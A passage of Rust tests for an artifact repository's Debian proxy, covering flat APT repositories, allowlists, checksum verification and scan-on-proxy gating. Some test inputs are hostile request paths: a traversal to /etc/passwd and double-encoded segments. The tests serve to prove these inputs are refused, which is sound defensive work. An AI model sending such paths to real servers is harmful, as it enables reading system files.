             -----BEGIN PGP SIGNATURE-----\n\nc2lnbmF0dXJl\n-----END PGP SIGNATURE-----\n",
            sha256_hex(packages.as_bytes()),
            packages.len(),
            sha256_hex(&packages_gz),
            packages_gz.len()
        )
        .into_bytes();

        let server = MockServer::start().await;
        let ok = |p: String, body: Vec<u8>| {
            Mock::given(method("GET"))
                .and(wm_path(p))
                .respond_with(ResponseTemplate::new(200).set_body_bytes(body))
        };
        ok(format!("{BASE}/InRelease"), in_release.clone())
            .mount(&server)
            .await;
        ok(format!("{BASE}/Packages.gz"), packages_gz.clone())
            .mount(&server)
            .await;
        ok(
            format!("{BASE}/Packages"),
            b"Package: tampered\n\n".to_vec(),
        )
        .mount(&server)
        .await;
        ok(format!("{BASE}/{DEB}"), deb.clone())
            .mount(&server)
            .await;
        Mock::given(method("GET"))
            .and(wm_path(format!("{BASE}/dists/stable/InRelease")))
            .respond_with(ResponseTemplate::new(403))
            .mount(&server)
            .await;
        // Not part of an APT flat repository: must never be fetched.
        Mock::given(method("GET"))
            .and(wm_path(format!("{BASE}/robots.txt")))
            .respond_with(ResponseTemplate::new(200).set_body_string("nope"))
            .expect(0)
            .mount(&server)
            .await;
        FlatUpstream {
            server,
            in_release,
            packages_gz,
            deb,
        }
    }

    #[test]
    fn classify_flat_path_accepts_only_apt_flat_shapes() {
        use FlatRequestKind::*;
        for (path, kind) in [
            ("InRelease", Some(ReleaseDocument)),
            ("Release", Some(ReleaseDocument)),
            ("sub/InRelease", Some(ReleaseDocument)),
            ("Release.gpg", Some(ReleaseSignature)),
            ("Packages", Some(Index)),
            ("Packages.gz", Some(Index)),
            ("Packages.xz", Some(Index)),
            ("Packages.lzma", Some(Index)),
            ("Sources.xz", Some(Index)),
            ("Translation-en", Some(Index)),
            ("by-hash/SHA256/abc", Some(Index)),
            (DEB, Some(Package)),
            ("foo_1.0_all.udeb", Some(Package)),
            ("robots.txt", None),
            ("index.html", None),
            ("Release.key", None),
            ("dists/stable/InRelease", None),
            ("", None),
        ] {
            assert_eq!(classify_flat_path(path), kind, "{path}");
        }
    }

    #[test]
    fn flat_suite_dir_and_release_relative_path() {
        assert_eq!(flat_suite_dir("Packages.gz"), "");
        assert_eq!(flat_suite_dir("sub/Packages.gz"), "sub");
        assert_eq!(flat_suite_dir("by-hash/SHA256/abc"), "");
        assert_eq!(flat_suite_dir("sub/by-hash/SHA256/abc"), "sub");
        assert_eq!(
            flat_release_relative("sub/Packages.gz", "sub"),
            "Packages.gz"
        );
        assert_eq!(flat_release_relative("Packages.gz", ""), "Packages.gz");
        assert_eq!(flat_release_path("", "InRelease"), "InRelease");
        assert_eq!(
            flat_release_path("dists/trixie", "InRelease"),
            "dists/trixie/InRelease"
        );
        assert_eq!(
            flat_packages_index_candidates(DEB),
            vec![
                "Packages",
                "Packages.gz",
                "Packages.xz",
                "amd64/Packages",
                "amd64/Packages.gz",
                "amd64/Packages.xz"
            ]
        );
    }

    #[test]
    fn gate_flat_request_applies_dist_and_arch_allowlists() {
        let base = format!("https://prod-cdn.packages.k8s.io{BASE}");
        let open = DebianRepositoryConfig::default();
        assert_eq!(
            gate_flat_request(&open, &base, "InRelease").unwrap(),
            ("InRelease".to_string(), FlatRequestKind::ReleaseDocument)
        );
        assert!(gate_flat_request(&open, &base, "robots.txt").is_err());
        assert!(gate_flat_request(&open, &base, "amd64/../../../etc/passwd").is_err());

        // A distribution allowlist names suites; the flat suite is `/`.
        let suites = DebianRepositoryConfig {
            distribution_paths: vec!["bookworm".into()],
            ..Default::default()
        };
        assert!(gate_flat_request(&suites, &base, "InRelease").is_err());
        let flat_listed = DebianRepositoryConfig {
            distribution_paths: vec!["/".into()],
            ..Default::default()
        };
        assert!(gate_flat_request(&flat_listed, &base, "InRelease").is_ok());

        // Architecture allowlist: gated on the package filename, fail closed.
        let arm_only = DebianRepositoryConfig {
            architectures: vec!["arm64".into()],
            ..Default::default()
        };
        assert!(gate_flat_request(&arm_only, &base, DEB).is_err());
        assert!(gate_flat_request(&arm_only, &base, "arm64/kubectl_1.34.0-1.1_arm64.deb").is_ok());
        assert!(gate_flat_request(&arm_only, &base, "amd64/not-a-deb-name.deb").is_err());
        // Indices are not arch-scoped in a flat repository.
        assert!(gate_flat_request(&arm_only, &base, "Packages.gz").is_ok());
    }

    #[tokio::test]
    async fn remote_serves_flat_repository_like_pkgs_k8s_io_4619() {
        let Some(fx) = tdh::Fixture::setup("remote", "debian").await else {
            return;
        };
        let up = flat_upstream().await;
        let upstream = format!("{}{BASE}/", up.server.uri());
        let (state, _cache) = tdh::rewire_remote_proxy(&fx, &upstream).await;
        let app = || tdh::router_anon(super::router(), state.clone());
        let get = |p: &str| tdh::get(format!("/{}/{}", fx.repo_key, p));

        let (status, body) = tdh::send(app(), get("InRelease")).await;
        assert_eq!(status, StatusCode::OK, "{}", String::from_utf8_lossy(&body));
        assert_eq!(
            &body[..],
            &up.in_release[..],
            "InRelease is served byte-for-byte"
        );

        let (status, body) = tdh::send(app(), get("Packages.gz")).await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(&body[..], &up.packages_gz[..]);

        // Tier A: an index the signed Release does not vouch for is refused.
        let (status, _) = tdh::send(app(), get("Packages")).await;
        assert_eq!(status, StatusCode::BAD_GATEWAY);

        let (status, body) = tdh::send(app(), get(DEB)).await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(&body[..], &up.deb[..]);
        // Tier B: the body matches the SHA-256 the cached Packages records,
        // so the tee writer commits it (asynchronously, after the stream).
        let proxy = state.proxy_service.as_deref().expect("proxy");
        assert_eq!(
            resolve_flat_expected_checksum(proxy, &fx.repo_key, DEB)
                .await
                .expect("resolve"),
            Some(sha256_hex(&up.deb)),
            "the cached flat Packages index vouches for the package"
        );
        let mut cached = false;
        for _ in 0..50 {
            if proxy
                .get_cached_artifact_by_path(&fx.repo_key, DEB)
                .await
                .expect("cache read")
                .is_some()
            {
                cached = true;
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
        }
        assert!(
            cached,
            "a package matching the cached Packages SHA-256 is committed to the cache"
        );

        let (status, _) = tdh::send(app(), get("robots.txt")).await;
        assert_eq!(
            status,
            StatusCode::NOT_FOUND,
            "not an APT path: never proxied"
        );

        // The suite form against a flat upstream: 404 naming the flat form,
        // instead of the 502 the CDN's 403 used to produce.
        let (status, body) = tdh::send(app(), get("dists/stable/InRelease")).await;
        assert_eq!(status, StatusCode::NOT_FOUND);
        let text = String::from_utf8_lossy(&body);
        assert!(text.contains("flat") && text.contains(" /`"), "{text}");
    }

    #[tokio::test]
    async fn flat_repository_setting_refuses_dists_without_contacting_upstream_4619() {
        let Some(fx) = tdh::Fixture::setup("remote", "debian").await else {
            return;
        };
        let up = flat_upstream().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("{BASE}/dists/stable/Release")))
            .respond_with(ResponseTemplate::new(200).set_body_string("Suite: stable\n"))
            .expect(0)
            .mount(&up.server)
            .await;
        sqlx::query(
            "INSERT INTO repository_config (repository_id, key, value) VALUES ($1, $2, $3)",
        )
        .bind(fx.repo_id)
        .bind(DEBIAN_CONFIG_KEY)
        .bind(r#"{"flat_repository": true}"#)
        .execute(&fx.pool)
        .await
        .expect("set debian config");
        let upstream = format!("{}{BASE}", up.server.uri());
        let (state, _cache) = tdh::rewire_remote_proxy(&fx, &upstream).await;
        let app = || tdh::router_anon(super::router(), state.clone());

        let (status, body) = tdh::send(
            app(),
            tdh::get(format!("/{}/dists/stable/Release", fx.repo_key)),
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);
        assert!(String::from_utf8_lossy(&body).contains("flat"));

        let (status, _) = tdh::send(app(), tdh::get(format!("/{}/InRelease", fx.repo_key))).await;
        assert_eq!(status, StatusCode::OK, "the flat form is still served");
    }

    #[tokio::test]
    async fn virtual_repository_serves_flat_member_4619() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let up = flat_upstream().await;
        let tmp = std::env::temp_dir().join(format!("flat-virt-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let (member_id, member_key, _) = tdh::create_repo(&pool, "remote", "debian").await;
        sqlx::query("UPDATE repositories SET upstream_url = $1 WHERE id = $2")
            .bind(format!("{}{BASE}", up.server.uri()))
            .bind(member_id)
            .execute(&pool)
            .await
            .expect("member upstream");
        tdh::publish_repo(&pool, member_id).await;
        let (virtual_id, virtual_key, _) = tdh::create_repo(&pool, "virtual", "debian").await;
        sqlx::query(
            "INSERT INTO virtual_repo_members (virtual_repo_id, member_repo_id, priority) \
             VALUES ($1, $2, 1)",
        )
        .bind(virtual_id)
        .bind(member_id)
        .execute(&pool)
        .await
        .expect("enrol member");
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let state = tdh::build_state_with_proxy(pool.clone(), root, proxy);
        let app = || tdh::router_anon(super::router(), state.clone());

        let (status, body) = tdh::send(app(), tdh::get(format!("/{virtual_key}/InRelease"))).await;
        let (deb_status, deb) = tdh::send(app(), tdh::get(format!("/{virtual_key}/{DEB}"))).await;

        let _ = sqlx::query("DELETE FROM virtual_repo_members WHERE virtual_repo_id = $1")
            .bind(virtual_id)
            .execute(&pool)
            .await;
        let _ = sqlx::query("DELETE FROM repositories WHERE id = ANY($1)")
            .bind(vec![virtual_id, member_id])
            .execute(&pool)
            .await;
        let _ = member_key;

        assert_eq!(status, StatusCode::OK);
        assert_eq!(&body[..], &up.in_release[..]);
        assert_eq!(deb_status, StatusCode::OK);
        assert_eq!(&deb[..], &up.deb[..]);
    }
}

/// #4111: scan-on-proxy for Debian packages, Remote and Virtual. The shared
/// archive scenarios on the pool route, the `dists/` and flat layouts, the
/// identity rule and the release lookup.
#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod scan_on_proxy_4111 {
    use super::*;
    use crate::api::handlers::proxy_scan_archive::test_support::{
        self as ts, archive_scan_suite, deb_with_control, ArchiveCase, Rig,
    };
    use crate::api::handlers::proxy_scan_archive::ArchiveIdentity;
    use crate::api::handlers::test_db_helpers as tdh;

    /// The pin the gate grades `deb()` as: its `+deb12u1` names Debian 12.
    fn pin() -> Option<crate::services::scanner_service::ExpectedComponent> {
        crate::services::scanner_service::ExpectedComponent::os_package(
            crate::services::scanner_service::ComponentEcosystem::Debian,
            "libdtf",
            "1.0-1+deb12u1",
            crate::services::scanner_service::OsPackageContext {
                release: crate::services::scanner_service::OsRelease::new("debian", "12")?,
                arch: "amd64".to_string(),
                source: Some("dtf".to_string()),
            },
        )
    }

    const FILE: &str = "libdtf_1.0-1+deb12u1_amd64.deb";
    const POOL: &str = "pool/main/d/dtf";

    /// A real `.deb` for `FILE`; the random description keeps every
    /// fixture's digest unique.
    fn deb() -> Vec<u8> {
        deb_with_control(&format!(
            "Package: libdtf\nSource: dtf (1.0-1+deb12u1)\nVersion: 1.0-1+deb12u1\n\
             Architecture: amd64\nDescription: {}\n",
            uuid::Uuid::new_v4()
        ))
    }

    fn case(_mock: &str) -> ArchiveCase {
        let path = format!("{POOL}/{FILE}");
        ArchiveCase {
            format: "debian",
            router: super::router,
            uri: Box::new(|key| format!("/{key}/{POOL}/{FILE}")),
            package_path: format!("/{path}"),
            extra: Vec::new(),
            body: deb(),
            recorded_path: path,
            file: FILE.to_string(),
            pin: pin(),
        }
    }

    archive_scan_suite!(case);

    /// #5076: a row the scanning Remote holds itself is served through the
    /// gate, as the proxied file is. Fails on `main`: the row streamed
    /// ungated (200, no `X-AK-Scan`) under every policy.
    #[tokio::test]
    async fn a_stored_row_of_a_scanning_remote_is_gated_5076() {
        crate::api::handlers::proxy_scan_archive::test_support::stored_row_is_gated(
            case,
            crate::api::handlers::proxy_scan_archive::test_support::StoredRowSeed {
                path: format!("{POOL}/{FILE}"),
                name: "libdtf".to_string(),
                version: "1.0-1+deb12u1".to_string(),
            },
        )
        .await;
    }

    /// A vendor layout keeping the binaries under `dists/` (#3596).
    fn dists_case(_mock: &str) -> ArchiveCase {
        let path = format!("dists/bookworm/main/binary-amd64/{FILE}");
        ArchiveCase {
            format: "debian",
            router: super::router,
            uri: Box::new(|key| format!("/{key}/dists/bookworm/main/binary-amd64/{FILE}")),
            package_path: format!("/{path}"),
            extra: Vec::new(),
            body: deb(),
            recorded_path: path,
            file: FILE.to_string(),
            pin: pin(),
        }
    }

    /// A flat repository (`deb <uri> /`).
    fn flat_case(_mock: &str) -> ArchiveCase {
        ArchiveCase {
            format: "debian",
            router: super::router,
            uri: Box::new(|key| format!("/{key}/{FILE}")),
            package_path: format!("/{FILE}"),
            extra: Vec::new(),
            body: deb(),
            recorded_path: FILE.to_string(),
            file: FILE.to_string(),
            pin: pin(),
        }
    }

    #[tokio::test]
    async fn a_package_under_dists_is_gated() {
        ts::vulnerable_is_blocked(dists_case).await;
        ts::fail_closed_without_a_verdict_is_locked(dists_case).await;
        ts::virtual_member_is_gated(dists_case).await;
        ts::without_scan_on_proxy_streams_unscanned(dists_case).await;
    }

    /// `x.DEB` under `dists/` is held by a `fail_closed` Remote, and by a
    /// Virtual over one, like `x.deb`. Without the rule it was served as an
    /// index: 200. The control, an index, still streams.
    #[tokio::test]
    async fn a_package_ending_in_another_case_under_dists_is_gated() {
        let Some(rig) = Rig::new(dists_case, Some("fail_closed")).await else {
            return;
        };
        let dir = "dists/bookworm/main/binary-amd64";
        let upper = FILE.replace(".deb", ".DEB");
        let index = "dists/bookworm/main/dep11/Components-amd64.yml.gz";
        for rel in [format!("{dir}/{upper}"), index.to_string()] {
            wiremock::Mock::given(wiremock::matchers::method("GET"))
                .and(wiremock::matchers::path(format!("/{rel}")))
                .respond_with(wiremock::ResponseTemplate::new(200).set_body_bytes(deb()))
                .mount(&rig.server)
                .await;
        }
        for key in [rig.fx.repo_key.clone(), rig.virtual_key.clone()] {
            for (rel, expected) in [
                (format!("{dir}/{FILE}"), StatusCode::LOCKED),
                (format!("{dir}/{upper}"), StatusCode::LOCKED),
                (index.to_string(), StatusCode::OK),
            ] {
                let (status, _, _) = tdh::send_with_headers(
                    tdh::router_anon(super::router(), rig.state.clone()),
                    tdh::get(format!("/{key}/{rel}")),
                )
                .await;
                assert_eq!(status, expected, "{key}: {rel}");
            }
        }
        rig.teardown().await;
    }

    #[tokio::test]
    async fn a_flat_repository_package_is_gated() {
        ts::vulnerable_is_blocked(flat_case).await;
        ts::fail_closed_without_a_verdict_is_locked(flat_case).await;
        ts::fail_open_first_pull_is_served_pending(flat_case).await;
        ts::virtual_member_is_gated(flat_case).await;
    }

    /// #4365 item 3: an ambiguous segment on a proxying repository is a 400
    /// before anything is fetched, on every package route.
    #[tokio::test]
    async fn an_ambiguous_segment_is_refused_on_every_route() {
        let Some(rig) = Rig::new(case, Some("fail_closed")).await else {
            return;
        };
        for key in [rig.fx.repo_key.clone(), rig.virtual_key.clone()] {
            for uri in [
                format!("/{key}/{POOL}/{FILE}%3F.dsc"),
                format!("/{key}/{POOL}/{FILE}%23x"),
                format!("/{key}/dists/bookworm/main/binary-amd64/{FILE}%3Fx"),
                format!("/{key}/{FILE}%3B"),
                // Encoded twice: the upstream would decode what is left.
                format!("/{key}/{POOL}/{}", FILE.replace(".deb", "%252edeb")),
                format!("/{key}/dists/bookworm/main/binary-%2561md64/{FILE}"),
                format!("/{key}/{}", FILE.replace(".deb", "%252edeb")),
                format!("/{key}/{POOL}/{}", FILE.replace(".deb", "%25252edeb")),
            ] {
                let (status, _, _) = tdh::send_with_headers(
                    tdh::router_anon(super::router(), rig.state.clone()),
                    tdh::get(uri.clone()),
                )
                .await;
                assert_eq!(status, StatusCode::BAD_REQUEST, "{uri}");
            }
        }
        assert_eq!(
            rig.package_fetches().await,
            0,
            "nothing reached the upstream"
        );
        rig.teardown().await;
    }

    /// The escapes a Debian path may really carry are left to the other
    /// checks; every other one is refused, on a proxying repository only.
    #[test]
    fn only_an_epoch_or_separator_escape_is_left_in_a_debian_path() {
        let repo = |repo_type| {
            tdh::make_repo_info(
                uuid::Uuid::nil(),
                "deb",
                std::path::Path::new("/tmp"),
                repo_type,
                None,
            )
        };
        for ok in [
            "d/dtf/dtf_1%3a2.0-1_amd64.deb",
            "d/dtf/dtf_1%3A2.0-1_amd64.deb",
            "d/dtf/dtf_1:2.0~rc1+b1-1_amd64.deb",
            "d%2fdtf/dtf_1.0_amd64.deb",
            "d%5Cdtf/dtf_1.0_amd64.deb",
        ] {
            assert!(
                reject_ambiguous_debian_segments(&repo("remote"), &[ok]).is_ok(),
                "{ok}"
            );
        }
        for bad in [
            "d/dtf/dtf_1.0_amd64%2edeb",
            "d/dtf/%64tf_1.0_amd64.deb",
            "d/dtf/dtf_1%3a2.0_amd64%2Edeb",
            "d/dtf/dtf_1%%3a2e0_amd64.deb",
            "d/dtf/dtf_1%253a2.0_amd64.deb",
            "d/dtf/dtf_1.0_amd64.deb?x",
        ] {
            for repo_type in ["remote", "virtual"] {
                let refused = reject_ambiguous_debian_segments(&repo(repo_type), &["main", bad])
                    .expect_err("an escape is refused");
                assert_eq!(refused.status(), StatusCode::BAD_REQUEST, "{bad}");
            }
            assert!(
                reject_ambiguous_debian_segments(&repo("local"), &[bad]).is_ok(),
                "{bad}"
            );
        }
    }

    /// A pool package whose version names no release (`1.0-1`).
    fn unmarked_case(_mock: &str) -> ArchiveCase {
        const UNMARKED: &str = "libdtf_1.0-1_amd64.deb";
        let path = format!("{POOL}/{UNMARKED}");
        ArchiveCase {
            format: "debian",
            router: super::router,
            uri: Box::new(|key| format!("/{key}/{POOL}/{UNMARKED}")),
            package_path: format!("/{path}"),
            extra: Vec::new(),
            body: deb_with_control(&format!(
                "Package: libdtf\nVersion: 1.0-1\nArchitecture: amd64\nDescription: {}\n",
                uuid::Uuid::new_v4()
            )),
            recorded_path: path,
            file: UNMARKED.to_string(),
            pin: None,
        }
    }

    /// #4952 on Debian: the release is part of what a verdict was graded
    /// as. With no release determinable the pull is inconclusive, and it
    /// does not inherit a clean verdict the same bytes were graded on Debian
    /// 12 (fail-open serves it pending); once the remote's `Release` names
    /// Debian 12, that verdict is this pull's and is reused.
    #[tokio::test]
    async fn without_a_release_a_pull_never_inherits_a_clean_verdict() {
        use crate::services::scanner_service::{
            ComponentEcosystem, ExpectedComponent, OsPackageContext, OsRelease,
        };
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let graded_on_12 = ExpectedComponent::os_package(
            ComponentEcosystem::Debian,
            "libdtf",
            "1.0-1",
            OsPackageContext {
                release: OsRelease::new("debian", "12").expect("release"),
                arch: "amd64".to_string(),
                source: None,
            },
        )
        .expect("pinnable");
        crate::services::proxy_scan_service::ProxyScanService::new(rig.fx.pool.clone())
            .record_verdict_with_catalog(
                &rig.digest(),
                "grype",
                "clean",
                0,
                0,
                0,
                0,
                0,
                None,
                Some("grype-4952-test"),
                Some(rig.fx.repo_id),
                Some(1),
                Some(&graded_on_12.pin_identity()),
            )
            .await
            .expect("seed verdict");

        let (status, served, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(
            ts::scan_header(&headers).as_deref(),
            Some("pending"),
            "no release: inconclusive, never the Debian 12 verdict"
        );
        assert_eq!(&served[..], &rig.case.body[..]);

        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path("/dists/bookworm/Release"))
            // #5695: the Release names the index by its SHA-256.
            .respond_with(
                wiremock::ResponseTemplate::new(200)
                    .set_body_string(plain_release(packages_listing(&rig).as_bytes())),
            )
            .mount(&rig.server)
            .await;
        let _ = tdh::send_with_headers(
            tdh::router_anon(super::router(), rig.state.clone()),
            tdh::get(format!("/{}/dists/bookworm/Release", rig.fx.repo_key)),
        )
        .await;
        let listing = packages_listing(&rig);
        pull_through(
            &rig,
            "dists/bookworm/main/binary-amd64/Packages",
            listing.into_bytes(),
        )
        .await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(
            ts::scan_header(&headers).as_deref(),
            Some("clean"),
            "the remote names Debian 12: the verdict graded on Debian 12 is reused"
        );
        rig.teardown().await;
    }

    /// The release a pool package is graded against comes from the `Release`
    /// of the suite whose cached index lists it: with none cached, from nothing.
    #[tokio::test]
    async fn the_release_comes_from_the_remotes_cached_release() {
        let Some(rig) = Rig::new(case, Some("fail_closed")).await else {
            return;
        };
        let proxy = rig.state.proxy_service.clone().expect("proxy");
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1+deb12u1_amd64.deb",
        };
        let (expected, release) = deb_member_digest_and_release(
            &rig.state,
            &proxy,
            (rig.fx.repo_id, &rig.fx.repo_key, &rig.server.uri()),
            route,
        )
        .await
        .expect("lookup");
        assert_eq!((expected, release), (None, None));

        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path("/dists/bookworm/Release"))
            // #5695: the Release names the index by its SHA-256.
            .respond_with(
                wiremock::ResponseTemplate::new(200)
                    .set_body_string(plain_release(packages_listing(&rig).as_bytes())),
            )
            .mount(&rig.server)
            .await;
        let _ = tdh::send_with_headers(
            tdh::router_anon(super::router(), rig.state.clone()),
            tdh::get(format!("/{}/dists/bookworm/Release", rig.fx.repo_key)),
        )
        .await;
        // A `Release` alone now has the index it names fetched (#5170, see
        // `an_index_no_client_fetched_is_read_from_what_the_release_names_5170`);
        // here a client fetches it.
        let listing = packages_listing(&rig);
        pull_through(
            &rig,
            "dists/bookworm/main/binary-amd64/Packages",
            listing.into_bytes(),
        )
        .await;
        let (_, release) = deb_member_digest_and_release(
            &rig.state,
            &proxy,
            (rig.fx.repo_id, &rig.fx.repo_key, &rig.server.uri()),
            route,
        )
        .await
        .expect("lookup");
        assert_eq!(release.map(|r| r.label()).as_deref(), Some("debian:12"));
        rig.teardown().await;
    }

    /// #2459 Tier B on the scanned path: bytes that disagree with the cached
    /// `Packages` digest are refused with 502 before the gate.
    #[tokio::test]
    async fn bytes_that_disagree_with_the_packages_digest_are_refused() {
        use crate::api::handlers::proxy_helpers::ScannedProxyFile;
        let Some(rig) = Rig::new(case, Some("fail_closed")).await else {
            return;
        };
        let proxy = rig.state.proxy_service.clone().expect("proxy");
        let file = crate::api::handlers::proxy_scan_archive::ScannedArchive {
            proxy: &proxy,
            kind: DebPackage {
                release: None,
                expected_sha256: Some("0".repeat(64)),
            },
            disposition: None,
        };
        let req = proxy_helpers::ScannedProxyRequest {
            repo_id: rig.fx.repo_id,
            repo_key: &rig.fx.repo_key,
            fetch_base: "http://upstream.invalid",
            format: RepositoryFormat::Debian,
            source_path: "pool/main/d/dtf/x.deb",
            cache_path: "pool/main/d/dtf/x.deb",
            filename: "x.deb",
            action: crate::services::proxy_scan_service::ProxyScanAction::FailClosed,
            severity_gate: crate::services::proxy_scan_service::ProxySeverityGate::BlockOnAny,
            ctx: None,
        };
        let bytes = Bytes::from(deb());
        let digest = crate::services::storage_service::StorageService::calculate_hash(&bytes);
        let refused = file
            .after_buffered_fetch(&rig.state, &req, &bytes, &digest)
            .await
            .expect_err("mismatch");
        assert_eq!(refused.status(), StatusCode::BAD_GATEWAY);
        let matching = crate::api::handlers::proxy_scan_archive::ScannedArchive {
            proxy: &proxy,
            kind: DebPackage {
                release: None,
                expected_sha256: Some(digest.clone()),
            },
            disposition: None,
        };
        assert!(matching
            .after_buffered_fetch(&rig.state, &req, &bytes, &digest)
            .await
            .is_ok());
        rig.teardown().await;
    }

    #[test]
    fn a_deb_that_is_the_requested_package_is_pinned_as_it() {
        let ArchiveIdentity::Pinned(pin) = deb_identity(FILE, &Bytes::from(deb()), None) else {
            panic!("a .deb whose control agrees is pinned");
        };
        assert_eq!(pin.name, "libdtf");
        assert_eq!(pin.version, "1.0-1+deb12u1");
        let os = pin.os.expect("an OS pin");
        assert_eq!(os.release.label(), "debian:12", "named by +deb12u1");
        assert_eq!(os.source.as_deref(), Some("dtf"));
        assert_eq!(os.arch, "amd64");

        // The remote's release wins over the version's.
        let ubuntu = crate::services::scanner_service::OsRelease::new("ubuntu", "22.04");
        let ArchiveIdentity::Pinned(pin) = deb_identity(FILE, &Bytes::from(deb()), ubuntu) else {
            panic!("pinned");
        };
        assert_eq!(pin.os.unwrap().release.label(), "ubuntu:22.04");

        // An epoch is in the control file, never in the pool file name.
        let epoch = deb_with_control(
            "Package: libdtf\nVersion: 2:1.0-1\nArchitecture: amd64\nDescription: x\n",
        );
        let ArchiveIdentity::Pinned(pin) = deb_identity(
            "libdtf_1.0-1_amd64.deb",
            &Bytes::from(epoch),
            crate::services::scanner_service::OsRelease::new("debian", "12"),
        ) else {
            panic!("pinned");
        };
        assert_eq!(pin.version, "2:1.0-1");
    }

    #[test]
    fn a_deb_that_is_not_the_requested_package_is_unestablished() {
        let bytes = Bytes::from(deb());
        for requested in [
            "other_1.0-1+deb12u1_amd64.deb",
            "libdtf_1.0-2+deb12u1_amd64.deb",
            "libdtf_1.0-1+deb12u1_arm64.deb",
        ] {
            assert!(
                matches!(
                    deb_identity(requested, &bytes, None),
                    ArchiveIdentity::Disagrees(_)
                ),
                "{requested}"
            );
        }
        // No release from the remote and none in the version: not graded.
        let unreleased = deb_with_control(
            "Package: libdtf\nVersion: 1.0-1\nArchitecture: amd64\nDescription: x\n",
        );
        assert!(matches!(
            deb_identity("libdtf_1.0-1_amd64.deb", &Bytes::from(unreleased), None),
            ArchiveIdentity::Unreadable(_)
        ));
        // Not a binary package name, not a package.
        for (name, body) in [
            ("dtf_1.0.orig.tar.xz", bytes.clone()),
            (FILE, Bytes::from_static(b"not a deb")),
        ] {
            assert!(
                matches!(
                    deb_identity(name, &body, None),
                    ArchiveIdentity::Unreadable(_)
                ),
                "{name}"
            );
        }
    }

    #[test]
    fn the_distribution_of_a_packages_index_path() {
        assert_eq!(
            packages_index_distribution("dists/bookworm/main/binary-amd64/Packages.xz", "main")
                .as_deref(),
            Some("bookworm")
        );
        assert_eq!(
            packages_index_distribution(
                "dists/bookworm/updates/main/binary-amd64/Packages",
                "main"
            )
            .as_deref(),
            Some("bookworm/updates")
        );
        assert_eq!(
            packages_index_distribution("dists/main/binary-amd64/Packages", "main"),
            None
        );
    }

    // -----------------------------------------------------------------------
    // #5170: the release a package is graded against is its own suite's.
    // -----------------------------------------------------------------------

    /// What a `.deb` of `version` is graded as in a suite naming `suite`:
    /// `Some(label)` when pinned, `None` when inconclusive.
    fn graded_as(version: &str, suite: Option<&str>) -> Option<String> {
        use crate::api::handlers::proxy_scan_archive::strip_version_epoch;
        use crate::services::scanner_service::OsRelease;
        let file = format!("libdtf_{}_amd64.deb", strip_version_epoch(version));
        let body = deb_with_control(&format!(
            "Package: libdtf\nVersion: {version}\nArchitecture: amd64\nDescription: x\n"
        ));
        let release = suite.map(|s| {
            let (id, v) = s.split_once(':').expect("id:version");
            OsRelease::new(id, v).expect("a graded release")
        });
        match deb_identity(&file, &Bytes::from(body), release) {
            ArchiveIdentity::Pinned(pin) => Some(pin.os.expect("OS pin").release.label()),
            _ => None,
        }
    }

    /// Every row is a version shape found in the real archives' indexes.
    #[test]
    fn a_version_marker_is_checked_against_the_release_its_suite_names() {
        const D12: Option<&str> = Some("debian:12");
        const D11: Option<&str> = Some("debian:11");
        const NOBLE: Option<&str> = Some("ubuntu:24.04");
        let graded: &[(&str, Option<&str>, &str)] = &[
            // A stable update in its own release, either separator.
            ("7.88.1-10+deb12u15", D12, "debian:12"),
            ("2.9.14+dfsg-1.3~deb12u6", D12, "debian:12"),
            ("1:9.2p1-2+deb12u3", D12, "debian:12"),
            // A native package has no revision: the marker is in its version.
            ("12.4+deb12u5", D12, "debian:12"),
            // binNMU and derivative suffixes after the marker.
            ("1.0-1+deb12u1+b2", D12, "debian:12"),
            // A backport in its suite.
            ("1.0-1~bpo12+1", D12, "debian:12"),
            ("6.1.76-1~bpo11+1", D11, "debian:11"),
            // A backport of a newer release's stable update: the rightmost
            // marker is the build's target.
            ("25.01+dfsg-1~deb13u1~bpo12+1", D12, "debian:12"),
            ("2.56.2-1+deb13u1~bpo12+1", D12, "debian:12"),
            // A newer release's update rebuilt for an older one's security suite.
            ("115.3.1-1+deb12u1~deb11u1", D11, "debian:11"),
            // No marker at all: the suite decides.
            ("2.10-3", D12, "debian:12"),
            ("1:1.2.13.dfsg-1", D12, "debian:12"),
            ("1.0-1~debug5", D12, "debian:12"),
            // Not release markers: upstream version text, not the revision.
            ("0.960+bzr41+deb10-4", D11, "debian:11"),
            ("0.6.0+deb1-6", D11, "debian:11"),
            ("13.0.1-1+deb131u", D12, "debian:12"),
            // Ubuntu: a marker on another family's package says nothing.
            ("3.0.2-0ubuntu1.10", NOBLE, "ubuntu:24.04"),
            ("2.0-1ubuntu0.24.04.1", NOBLE, "ubuntu:24.04"),
            ("1.0-1+deb12u1", NOBLE, "ubuntu:24.04"),
            ("1.0-1~bpo11+1", NOBLE, "ubuntu:24.04"),
            ("1.0-1~bpo24.04.1", NOBLE, "ubuntu:24.04"),
            // No suite release (a derivative's Origin, sid, nothing cached):
            // the rightmost marker, else nothing.
            ("1.0-1+deb12u1", None, "debian:12"),
            ("1.0-1+deb12u1+rpi1", None, "debian:12"),
            ("1.0-1+deb13u1~bpo12+1", None, "debian:12"),
            ("1:10.11.5+maria~deb12", None, "debian:12"),
            ("1.0-1~bpo70+1", None, "debian:7"),
        ];
        for (version, suite, want) in graded {
            assert_eq!(
                graded_as(version, *suite).as_deref(),
                Some(*want),
                "{version} in {suite:?}"
            );
        }
        let inconclusive: &[(&str, Option<&str>)] = &[
            // The marker names another Debian release than the suite.
            ("1.0-1+deb11u1", D12),
            ("1:15.0.2-0+deb11u1", D12),
            ("1.0-1~deb11u1", D12),
